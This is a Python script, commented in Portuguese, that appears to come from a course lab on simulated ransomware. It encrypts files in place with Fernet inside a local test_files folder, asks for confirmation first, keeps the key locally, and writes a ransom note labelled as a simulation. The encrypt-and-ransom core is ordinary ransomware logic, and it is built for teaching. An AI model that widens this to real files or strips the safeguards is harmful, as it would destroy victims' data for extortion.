"""
Laboratorio educacional de ransomware SIMULADO (desafio DIO).

Criptografa somente arquivos regulares dentro de test_files, ao lado
deste script. Nao percorre o restante do computador, nao segue atalhos
e pede confirmacao antes de alterar qualquer coisa.

Uso (a partir desta pasta):
    python preparar_arquivos.py
    python ransomware.py
    python descriptografar.py
"""

from __future__ import annotations

import os
import sys
from pathlib import Path

from cryptography.fernet import Fernet

PASTA = Path(__file__).resolve().parent
PASTA_ALVO = PASTA / "test_files"
ARQUIVO_CHAVE = PASTA / "chave.key"
NOTA = PASTA / "LEIA_ISSO.txt"


def gerar_chave() -> bytes:
    """Gera uma chave Fernet (AES-128 em modo CBC + HMAC) e grava chave.key."""
    chave = Fernet.generate_key()
    ARQUIVO_CHAVE.write_bytes(chave)
    return chave


def carregar_chave() -> bytes:
    if not ARQUIVO_CHAVE.is_file():
        raise FileNotFoundError("chave.key nao encontrada. Rode ransomware.py antes.")
    return ARQUIVO_CHAVE.read_bytes()


def caminho_permitido(caminho: Path) -> bool:
    """Aceita apenas arquivo regular, sem link simbolico, dentro de test_files."""
    if caminho.is_symlink() or not caminho.is_file():
        return False
    raiz = PASTA_ALVO.resolve()
    try:
        caminho.resolve().relative_to(raiz)
    except ValueError:
        return False
    if caminho.suffix.lower() in {".py", ".key"}:
        return False
    if caminho.name == NOTA.name:
        return False
    return True


def encontrar_arquivos(diretorio: Path) -> list[Path]:
    if not diretorio.is_dir():
        raise FileNotFoundError(
            f"Pasta nao encontrada: {diretorio}\nRode: python preparar_arquivos.py"
        )
    encontrados: list[Path] = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = Path(raiz) / nome
            if caminho_permitido(caminho):
                encontrados.append(caminho)
            else:
                print(f"Ignorado: {caminho}")
    return encontrados


def criptografar_arquivo(arquivo: Path, chave: bytes) -> None:
    fernet = Fernet(chave)
    dados = arquivo.read_bytes()
    # Token Fernet comeca com o prefixo fixo gAAAA (versao 0x80 em base64).
    if dados.startswith(b"gAAAA"):
        print(f"Ja criptografado, pulando: {arquivo.name}")
        return
    arquivo.write_bytes(fernet.encrypt(dados))
    print(f"Criptografado: {arquivo.relative_to(PASTA)}")


def criar_mensagem_resgate() -> None:
    """Grava a nota de resgate do exemplo da aula, marcada como simulacao."""
    NOTA.write_text(
        "\n".join(
            [
                "===== SIMULACAO EDUCACIONAL — NAO E UM ATAQUE REAL =====",
                "Laboratorio do desafio DIO. Nao pague nenhum resgate.",
                "Para restaurar os arquivos de teste: python descriptografar.py",
                "",
                "Seus arquivos foram criptografados!",
                "Envie 1 bitcoin para o endereco X e envie o comprovante!",
                "Depois disso, enviaremos a chave para voce recuperar seus dados.",
                "",
                "O trecho acima reproduz o exemplo visto em aula e so vale",
                "para os arquivos ficticios da pasta test_files.",
                "",
            ]
        ),
        encoding="utf-8",
    )


def confirmar() -> bool:
    if os.environ.get("CONFIRMAR") == "SIM":
        return True
    print("SIMULACAO EDUCACIONAL")
    print("Serao criptografados apenas os arquivos dentro de:")
    print(f"  {PASTA_ALVO}")
    print("Digite SIM para continuar.")
    try:
        resposta = input("> ")
    except EOFError:
        return False
    return resposta.strip().upper() == "SIM"


def main() -> None:
    if not confirmar():
        print("Cancelado. Nenhum arquivo foi alterado.")
        sys.exit(0)
    chave = gerar_chave()
    arquivos = encontrar_arquivos(PASTA_ALVO)
    if not arquivos:
        print("Nenhum arquivo de teste para criptografar.")
        sys.exit(1)
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Simulacao concluida.")
    print(f"Nota de resgate: {NOTA.name}")
    print("Chave local (nao compartilhe): chave.key")


if __name__ == "__main__":
    main()
